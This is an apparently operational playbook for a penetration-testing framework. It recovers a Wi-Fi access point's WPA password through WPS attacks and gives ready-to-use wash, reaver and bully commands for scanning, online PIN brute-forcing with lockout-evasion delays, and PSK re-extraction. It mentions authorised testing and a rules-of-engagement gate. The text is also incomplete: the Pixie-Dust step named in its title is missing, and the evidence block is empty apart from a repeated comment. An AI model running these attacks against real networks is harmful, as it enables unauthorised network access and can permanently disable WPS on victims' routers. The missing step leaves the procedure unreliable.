---
name: "WPS Pixie-Dust + Online PIN Brute"
description: "WPS Pixie-Dust offline nonce attack (reaver -K / pixiewps) and fallback online PIN brute (bully) to recover the AP's WPA PSK without capturing a handshake."
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# WPS Pixie-Dust + Online PIN Brute

> Pixie-Dust is a single-association offline attack — quiet by
> wireless IDS standards. Online brute is loud, triggers lockout on
> most modern APs, and should be gated behind `posture=loud`. When
> Pixie-Dust succeeds, reaver returns the full WPA PSK directly —
> no handshake capture or hashcat cracking required.

## Prerequisites

- Monitor-mode adapter.
- Tools: `wash`, `reaver`, `bully`, `pixiewps` (installed as reaver dependency on Kali).
- Target AP must have WPS enabled (check with `wash`).

## Step 1 — Enumerate WPS-enabled APs

```bash
# Scan for WPS-enabled APs on all channels
sudo wash -i <mon-iface> --ignore-fcs 2>/dev/null

# Key columns in wash output:
# BSSID | Ch | dBm | WPS | Lck | Vendor | ESSID
# WPS = WPS version (1.0 / 2.0)
# Lck = WPS Locked (Yes/No) — locked APs resist online brute;
#       Pixie-Dust may still work if the nonce is weak.

# Targeted scan on a single channel
sudo wash -i <mon-iface> -c <CHANNEL> --ignore-fcs 2>/dev/null
```

## Step 3 — Fallback online PIN brute (posture=loud only)

If Pixie-Dust fails (nonces are random), fall back to online PIN brute.
The WPS PIN space is 10^8 but the last digit is a checksum, and the
verifier splits the PIN: M1–M4 test the first 4 digits (10^4 = 10000
attempts), M5–M7 test the last 3+checksum (10^3 = 1000 attempts).
Total: ~11,000 attempts.

```bash
# Online brute with reaver
sudo reaver -i <mon-iface> -b <BSSID> -c <CHANNEL> \
    -vv --delay=1 --lock-delay=60

# --delay=1      : 1s between attempts (reduces lockout)
# --lock-delay=60: wait 60s when AP locks WPS

# Online brute with bully (better lockout handling)
sudo bully <mon-iface> -b <BSSID> -c <CHANNEL> \
    --pixiewps-dir /usr/share/bully \
    -d -S -F -B -v 3
```

**RoE gate for online brute:**

```
HARD STOP: online WPS brute requires posture=loud in RoE.
  - Generates ~11,000 EAP-WPS associations → extremely loud.
  - Many APs lock WPS after 3–5 failed attempts (WPS Locked = Yes in wash).
  - Some APs brick WPS permanently after repeated lockouts.
  - Confirm target AP is in scope and WPS DoS/lockout is an accepted risk.
```

## Step 4 — On PIN recovery

When either method recovers the PIN, reaver/bully print the PSK:

```bash
# If PIN is known but PSK needs re-extraction (e.g., AP rebooted):
sudo reaver -i <mon-iface> -b <BSSID> -c <CHANNEL> -p <known_PIN> -vv
```

## Evidence

```python
# record this in Oddjob: add_finding or record_fact

# record this in Oddjob: add_finding or record_fact
```

## ZFP

1. Pcap of the WPS EAP exchange (airodump running during reaver — `cap-01.cap`).
2. reaver / bully console output showing PIN + PSK recovery line.
3. Optionally: `pixiewps -e <ES1> -r <ES2> ...` output showing offline nonce extraction.

## References

- Dominique Bongard, "Offline bruteforce attack on WiFi Protected Setup" (PixieDust, 2014).
- pixiewps: github.com/wiire-a/pixiewps
- reaver-wps-fork-t6x: github.com/t6x/reaver-wps-fork-t6x
- bully: github.com/nicowillis/bully
- `wpa2-psk` skill — alternative PSK capture if WPS fails.
